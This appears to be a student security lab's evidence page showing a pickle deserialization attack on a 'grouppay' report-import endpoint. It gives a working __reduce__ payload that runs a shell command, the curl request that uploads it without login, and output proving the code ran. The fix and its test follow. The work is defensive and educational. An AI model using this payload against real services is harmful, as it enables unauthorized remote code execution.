# Lab 7 - Dangerous conveniences: evidence (Task 7)

## Attack 1 - Pickle runs code

The payload's `__reduce__` runs this during `pickle.loads`:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("__import__('os').system('echo HACKED > /tmp/grouppay-lab7-proof') or {'expenses': []}",))
```

```bash
curl -X POST "$BASE/reports/import" -H 'Content-Type: application/octet-stream' --data-binary @evil.pkl
{"imported_rows":0}

cat /tmp/grouppay-lab7-proof
HACKED
```

**Result:** 200, and the server ran our code. No login was needed.

**Fix:** the import only accepts JSON up to 1 MB and checks it against `ReportIn`. The same request now gets 422 and writes no file.

**Test:** `test_pickle_rejected` in [test_dangerous_inputs.py](../tests/test_dangerous_inputs.py)
